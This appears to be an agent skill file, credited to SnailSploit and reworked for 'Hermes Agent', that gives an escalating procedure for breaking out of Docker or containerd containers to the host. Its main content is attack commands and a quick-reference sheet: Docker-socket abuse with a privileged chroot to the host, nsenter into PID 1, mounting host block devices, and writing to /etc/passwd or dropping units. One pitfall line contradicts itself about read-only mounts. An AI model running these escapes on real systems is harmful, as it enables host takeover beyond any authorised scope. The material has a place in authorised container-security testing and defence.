---
name: container-escape
description: "Break out of a Docker or containerd container to the host."
version: 0.1.0
author: SnailSploit / Kai Aizen (original), Hermes Agent (rework)
license: MIT
platforms: [linux]
metadata:
  hermes:
    upstream: https://github.com/SnailSploit/claude-red
    tags: [docker, container, escape, capabilities, breakout]
    related_skills: [kubernetes-attacks, linux-privesc, remote-docker-lab]
---

# Container Escape

Go from a shell inside a container to the host, in escalating order of precondition
strength: privileged config first, then socket exposure, then capabilities, then cgroups
and runtime CVEs. Phase detail and payloads are in `references/`.

## When to Use

- Shell inside a Docker, containerd, Podman or CRI-O container in scope.
- A pod that mounts a runtime socket, runs privileged, or carries `CAP_SYS_ADMIN`.
- A container test lab where the breakout is the exercise.

Don't use when the container is unprivileged with no sockets and the goal is only data
inside the pod; that is normal post-exploitation. Cluster-side RBAC lives in
`kubernetes-attacks`.

## Prerequisites

- Shell inside the container, and `capsh`, `mount`, `cgroup` tools where present.
- Ability to write to `/tmp` or `/dev/shm` for payloads.
- The host's container runtime name and version (`/proc/1/cgroup`, `docker info` if the
  socket is reachable), since CVE selection depends on it.

## Procedure

1. Confirm you are in a container: `ls -la /.dockerenv`, `/run/.containerenv`, `/proc/1/cgroup`,
   container-flavoured hostnames and env vars. Criterion: container confirmed, not assumed.
2. Read the configuration: `capsh --print`, `cat /proc/self/status | grep Cap`,
   `mount | grep -E 'overlay|proc|host'`, `ls -la /var/run/docker.sock`. Criterion: capability
   mask, mounts, and socket availability written down.
3. Privileged container (`CapEff` all-ones or `--privileged`): mount the host root or use
   `cgroup` release_agent. Criterion: host filesystem visible or a host command executed.
4. Docker/containerd socket reachable: `docker -H unix:///var/run/docker.sock run --privileged
   -v /:/host -it alpine chroot /host`. Criterion: host shell.
5. `CAP_SYS_ADMIN` alone: mount the host block device read-write from `/proc/mounts` or
   `/dev`, then write a key into `/etc/passwd` or drop a unit. Criterion: host file written.
6. `CAP_DAC_READ_SEARCH` (CVE-2014-3519 class) or `CAP_SYS_PTRACE`: read host files or
   `nsenter` into PID 1's namespace. Criterion: host process context.
7. Only then runtime CVEs (`runc`, `containerd`, `cri-o`) matched to the exact version.
   Criterion: escape reproduced, or each CVE ruled out with the reason.

## Quick Reference

```
ls -la /.dockerenv /run/.containerenv; cat /proc/1/cgroup
capsh --print; grep Cap /proc/self/status
mount | grep -E 'overlay|docker|host'
ls -la /var/run/docker.sock /run/containerd/containerd.sock
docker -H unix:///var/run/docker.sock ps
nsenter -t 1 -m -u -i -n -p -- sh
mkdir /tmp/h && mount /dev/sda1 /tmp/h
```

## Pitfalls

- `CAP_SYS_ADMIN` without a host device visible still cannot mount anything useful; check
  `/dev` before committing to that path.
- `nsenter -t 1` from inside a container enters PID 1 of the container, not the host, unless
  the PID namespace is shared (`--pid=host`).
- Docker socket access is root-equivalent but creates containers on the host; leave them
  named so cleanup is possible.
- `release_agent` is dead on cgroup v2; use `cgroup.subtree_control` and the v2 layout.
- Runtime CVEs need the exact patch level and often a second container to trigger.
- Writing to the host filesystem does not always mean execution: writable `/etc/passwd` on a
  read-only mount is still a win, but a host reboot is needed to use it, so check mounts first.

## Verification

- `hostname` and `cat /etc/hostname` differ from the container's, or the host's `/etc/shadow`
  is readable.
- `ps aux | head` shows host processes (systemd, docker daemon).
- A marker file written through the escape exists on the host after the container shell exits.

## References

_Read only the references the current step needs, one or two at a time._

| File | Topic |
|---|---|
| `references/01-phase-1-container-detection-and-enumeration.md` | Detection and enumeration |
| `references/02-phase-2-privileged-container-breakout.md` | Privileged breakout |
| `references/03-phase-3-docker-socket-abuse.md` | Socket abuse |
| `references/04-phase-4-capability-based-escapes.md` | Capability escapes |
| `references/05-phase-5-cgroup-escape-notify-on-release.md` | Cgroup escapes |
| `references/06-phase-6-runtime-cve-exploitation.md` | Runtime CVEs |
| `references/07-phase-7-kernel-exploits-from-container.md` | Kernel exploits |
| `references/08-detection-defender-view.md` | Detection |
| `references/09-engagement-cheatsheet.md` | Command sheet |
| `references/10-key-references.md` | External reading |
